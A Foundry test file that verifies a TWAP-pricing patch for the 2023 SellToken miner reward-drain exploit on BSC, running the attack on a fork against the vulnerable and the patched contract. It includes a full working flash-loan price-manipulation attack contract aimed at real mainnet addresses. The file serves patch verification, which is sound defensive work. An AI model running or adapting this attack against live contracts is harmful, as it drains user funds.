// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SellToken `miner` spot-price reward drain (BSC, June 2023).
//
// The fix (patch/fix.diff): sendMiner() and Resupply() no longer price the daily reward with
// getAmountsOut (the pools' spot quote at claim time). setBNB() checkpoints the Pancake V2
// cumulative prices for the new position, and a claim is priced at the time-weighted average
// price since that checkpoint (at least DAYSTIME old); a paid claim moves the checkpoint.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/miner.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-06-SELLC03_exp -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB, uint256 liquidity);
    function removeLiquidity(
        address tokenA,
        address tokenB,
        uint256 liquidity,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256 amountA, uint256 amountB);
}

interface IDPP {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IMiner {
    function setBNB(address token, address token1) external payable;
    function sendMiner(address token) external;
    function startID(address token) external view returns (uint256);
    function getbnb(address token, address bnbOrUsdt, uint256 bnb) external view returns (uint256);
    function selladdress(address token, uint256 id)
        external
        view
        returns (address pair, uint256 mybnb, uint256 daybnb, uint256 ds, uint256 time, uint256 sumAGK);
}

IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IERC20Like constant SELLC = IERC20Like(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
IMiner constant MINER = IMiner(0x84Be9475051a08ee5364fBA44De7FE83a5eCC4f1);
IERC20Like constant SELLC_USDT = IERC20Like(0x9523B023E1D2C490c65D26fad3691b024d0305D7);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IDPP constant DPP = IDPP(0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476);

/// The DeFiHackLabs attack from test/SELLC03_exp.sol, moved into its own contract so it can run
/// against both versions: register() is the setBNB deposit, attack() the DODO flash loan whose
/// callback is copied verbatim from the PoC.
contract SELLC03Attacker {
    constructor() {
        WBNB.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(ROUTER), type(uint256).max);
        SELLC.approve(address(ROUTER), type(uint256).max);
        SELLC_USDT.approve(address(ROUTER), type(uint256).max);
    }

    function register() external payable {
        MINER.setBNB{value: msg.value}(address(SELLC), address(USDT));
    }

    function attack() external {
        DPP.flashLoan(600 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(200 * 1e18, 0, path, address(this), block.timestamp);
        path[0] = address(SELLC);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SELLC.balanceOf(address(this)) * 1 / 100, 0, path, address(this), block.timestamp
        );
        ROUTER.addLiquidity(
            address(SELLC),
            address(USDT),
            SELLC.balanceOf(address(this)),
            USDT.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(400 * 1e18, 0, path, address(this), block.timestamp);
        MINER.sendMiner(address(SELLC));
        ROUTER.removeLiquidity(
            address(SELLC), address(USDT), SELLC_USDT.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );
        path[0] = address(SELLC);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SELLC.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        WBNB.transfer(address(DPP), 600 * 1e18);
    }

    receive() external payable {}
}

contract SELLC03PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x84be9475051a08ee5364fba44de7fe83a5ecc4f1.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 29_005_754);
        vm.label(address(MINER), "miner");
        vm.label(address(SELLC), "SELLC");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(USDT), "USDT");
        vm.label(address(SELLC_USDT), "SELLC_USDT");
        vm.label(address(ROUTER), "Router");
    }

    function _applyPatch() internal {
        vm.etch(address(MINER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same sequence as testExploit(): register with 0.01 BNB, wait one day, then the flash loan.
    function _registerAndWait() internal returns (SELLC03Attacker attacker) {
        attacker = new SELLC03Attacker();
        vm.deal(address(this), 0.01 ether);
        attacker.register{value: 0.01 ether}();
        vm.warp(block.timestamp + 1 * 86_400 + 1);
    }

    /// Control: the unpatched miner pays a reward priced off the stuffed SELLC/USDT pool.
    function test_vulnerable_minerDrained() public {
        SELLC03Attacker attacker = _registerAndWait();
        uint256 minerBefore = SELLC.balanceOf(address(MINER));
        attacker.attack();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: miner SELLC lost", minerBefore - SELLC.balanceOf(address(MINER)), 18);
        assertGt(profit, 100 ether, "vulnerable miner should be drained");
        assertGt(minerBefore - SELLC.balanceOf(address(MINER)), 1_000_000 ether, "miner pays over 1M SELLC");
    }

    /// The patched miner: the same attack gets only the TWAP-priced reward and cannot repay the loan.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SELLC03Attacker attacker = _registerAndWait();
        uint256 id = MINER.startID(address(SELLC));
        uint256 minerBefore = SELLC.balanceOf(address(MINER));
        uint256 dppBefore = WBNB.balanceOf(address(DPP));

        vm.expectRevert(bytes(""));
        attacker.attack();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: miner SELLC before", minerBefore, 18);
        emit log_named_decimal_uint("patched: miner SELLC after", SELLC.balanceOf(address(MINER)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker keeps no WBNB");
        assertEq(SELLC.balanceOf(address(MINER)), minerBefore, "miner keeps its SELLC");
        assertEq(WBNB.balanceOf(address(DPP)), dppBefore, "flash-loan pool untouched");
        (,,, uint256 ds,, uint256 sumAGK) = MINER.selladdress(address(SELLC), id);
        assertEq(ds, 0, "no day claimed");
        assertEq(sumAGK, 0, "nothing paid");
    }

    /// What the patched sendMiner would pay inside the attack: the reward the pool priced honestly
    /// over the day, not the 1.45M SELLC quote of the stuffed pool. The callback is cut right after
    /// sendMiner by reverting with the paid amount, so nothing else of the attack runs.
    function test_patched_rewardUsesDayAverageNotStuffedPool() public {
        _applyPatch();
        SELLC03Attacker attacker = _registerAndWait();
        uint256 id = MINER.startID(address(SELLC));
        (,, uint256 daybnb,,,) = MINER.selladdress(address(SELLC), id);
        uint256 honestQuote = MINER.getbnb(address(SELLC), address(USDT), daybnb); // no manipulation yet

        Probe probe = new Probe();
        vm.etch(address(attacker), address(probe).code); // same storage, callback that stops after sendMiner
        uint256 attackerSellcBefore = SELLC.balanceOf(address(attacker));
        uint256 minerBefore = SELLC.balanceOf(address(MINER));
        try SELLC03Attacker(payable(address(attacker))).attack() {
            fail();
        } catch (bytes memory err) {
            (uint256 paid, uint256 stuffedQuote) = abi.decode(_strip(err), (uint256, uint256));
            emit log_named_decimal_uint("patched: honest quote before the attack (SELLC)", honestQuote, 18);
            emit log_named_decimal_uint("patched: stuffed-pool spot quote at claim (SELLC)", stuffedQuote, 18);
            emit log_named_decimal_uint("patched: reward paid at the day TWAP (SELLC)", paid, 18);
            assertGt(stuffedQuote, 1_000_000 ether, "the pool is still stuffed at claim time");
            assertGt(paid, 0, "the position is paid");
            assertApproxEqRel(paid, honestQuote, 0.02e18, "paid at the honest price (within 2%)");
        }
        assertEq(SELLC.balanceOf(address(MINER)), minerBefore);
        assertEq(SELLC.balanceOf(address(attacker)), attackerSellcBefore);
    }

    /// An honest miner: deposit 1 BNB (USDT-priced position, like the attacker's), wait one day,
    /// claim on an untouched pool. The reward equals the spot quote within fee and price-impact
    /// rounding (the SELLC/USDT pool is thin), the position books one day, and the next day is paid
    /// after another day. (A WBNB-priced setBNB cannot run on this sparse fork dump: its
    /// addLiquidityETH reads a factory getPair slot the dump never captured.)
    function test_patched_honestClaimPaysDailyReward() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 2 ether);

        vm.startPrank(alice);
        MINER.setBNB{value: 1 ether}(address(SELLC), address(USDT));
        uint256 id = MINER.startID(address(SELLC));
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.5 ether}(0, path, alice, block.timestamp);
        vm.stopPrank();

        vm.warp(block.timestamp + 86_400 + 1);
        (,, uint256 daybnb,,,) = MINER.selladdress(address(SELLC), id);
        uint256 spotQuote = MINER.getbnb(address(SELLC), address(USDT), daybnb);
        uint256 aliceBefore = SELLC.balanceOf(alice);
        uint256 minerBefore = SELLC.balanceOf(address(MINER));

        vm.prank(alice);
        MINER.sendMiner(address(SELLC));

        uint256 paid = minerBefore - SELLC.balanceOf(address(MINER));
        emit log_named_decimal_uint("patched: honest daily reward (SELLC)", paid, 18);
        emit log_named_decimal_uint("patched: spot quote for the same day (SELLC)", spotQuote, 18);
        assertGt(paid, 0, "reward paid");
        assertGt(SELLC.balanceOf(alice), aliceBefore, "alice receives SELLC");
        assertApproxEqRel(paid, spotQuote, 0.02e18, "TWAP reward matches the undisturbed price");
        (,,, uint256 ds,, uint256 sumAGK) = MINER.selladdress(address(SELLC), id);
        assertEq(ds, 1, "one day booked");
        assertEq(sumAGK, paid, "sumAGK records the payout");

        // The next day accrues normally and is paid after another day.
        vm.warp(block.timestamp + 86_400 + 1);
        vm.prank(alice);
        MINER.sendMiner(address(SELLC));
        (,,, ds,,) = MINER.selladdress(address(SELLC), id);
        assertEq(ds, 2, "second day booked");
    }

    /// A position opened before the patch has no checkpoint: its first claim records one and pays
    /// nothing (time and ds unchanged), and a day later both accrued days are paid at the TWAP.
    function test_patched_legacyPositionPaidAfterCheckpoint() public {
        address bob = makeAddr("bob");
        vm.deal(bob, 2 ether);
        vm.startPrank(bob);
        MINER.setBNB{value: 1 ether}(address(SELLC), address(USDT)); // original code, no checkpoint
        uint256 id = MINER.startID(address(SELLC));
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 0.5 ether}(0, path, bob, block.timestamp);
        vm.stopPrank();
        (,,,, uint256 time0,) = MINER.selladdress(address(SELLC), id);

        _applyPatch();
        vm.warp(block.timestamp + 86_400 + 1);
        uint256 minerBefore = SELLC.balanceOf(address(MINER));
        vm.prank(bob);
        MINER.sendMiner(address(SELLC));
        (,,, uint256 ds, uint256 time1,) = MINER.selladdress(address(SELLC), id);
        assertEq(SELLC.balanceOf(address(MINER)), minerBefore, "first claim only checkpoints");
        assertEq(ds, 0, "no day booked yet");
        assertEq(time1, time0, "accrual time not advanced");

        vm.warp(block.timestamp + 86_400);
        vm.prank(bob);
        MINER.sendMiner(address(SELLC));
        uint256 sumAGK;
        (,,, ds,, sumAGK) = MINER.selladdress(address(SELLC), id);
        emit log_named_decimal_uint("patched: legacy position paid for 2 days (SELLC)", sumAGK, 18);
        assertEq(ds, 2, "both accrued days booked");
        assertGt(sumAGK, 0, "paid");
        assertEq(minerBefore - SELLC.balanceOf(address(MINER)), sumAGK, "paid from the miner");
    }

    function _strip(bytes memory err) internal pure returns (bytes memory out) {
        out = new bytes(err.length - 4);
        for (uint256 i = 0; i < out.length; i++) {
            out[i] = err[i + 4];
        }
    }
}

/// Runtime used only by test_patched_rewardUsesDayAverageNotStuffedPool: the attacker's callback up
/// to and including sendMiner, then a revert carrying what the miner paid and the stuffed spot quote.
contract Probe {
    error Paid(uint256 paid, uint256 stuffedQuote);

    function attack() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(ROUTER), type(uint256).max);
        SELLC.approve(address(ROUTER), type(uint256).max);
        SELLC_USDT.approve(address(ROUTER), type(uint256).max);
        DPP.flashLoan(600 * 1e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(200 * 1e18, 0, path, address(this), block.timestamp);
        path[0] = address(SELLC);
        path[1] = address(USDT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            SELLC.balanceOf(address(this)) * 1 / 100, 0, path, address(this), block.timestamp
        );
        ROUTER.addLiquidity(
            address(SELLC),
            address(USDT),
            SELLC.balanceOf(address(this)),
            USDT.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );
        path[0] = address(WBNB);
        path[1] = address(SELLC);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(400 * 1e18, 0, path, address(this), block.timestamp);
        uint256 id = MINER.startID(address(SELLC));
        (,, uint256 daybnb,,,) = MINER.selladdress(address(SELLC), id);
        uint256 stuffedQuote = MINER.getbnb(address(SELLC), address(USDT), daybnb);
        uint256 before = SELLC.balanceOf(address(MINER));
        MINER.sendMiner(address(SELLC));
        revert Paid(before - SELLC.balanceOf(address(MINER)), stuffedQuote);
    }
}
